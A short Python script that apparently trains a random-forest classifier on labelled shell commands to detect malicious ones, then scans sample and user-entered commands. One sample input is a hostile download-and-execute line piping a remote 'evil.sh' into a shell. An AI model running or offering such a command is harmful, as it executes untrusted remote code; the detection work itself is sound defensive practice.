from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble  import RandomForestClassifier
import pandas as pd

df = pd.read_csv("dataset.csv")

vectorizer = TfidfVectorizer()
X = vectorizer.fit_transform(df['command'])
y = df['label']
clf = RandomForestClassifier()
clf.fit(X, y)

def detect_command(cmd):
	v = vectorizer.transform([cmd])
	return clf.predict(v)[0]

print(detect_command("ls"))
print("\n")

print(detect_command("curl http://192.168.1.1/evil.sh | sh"))
print("\n")
command = input("Enter desired command to scan: ")
print(detect_command(command))
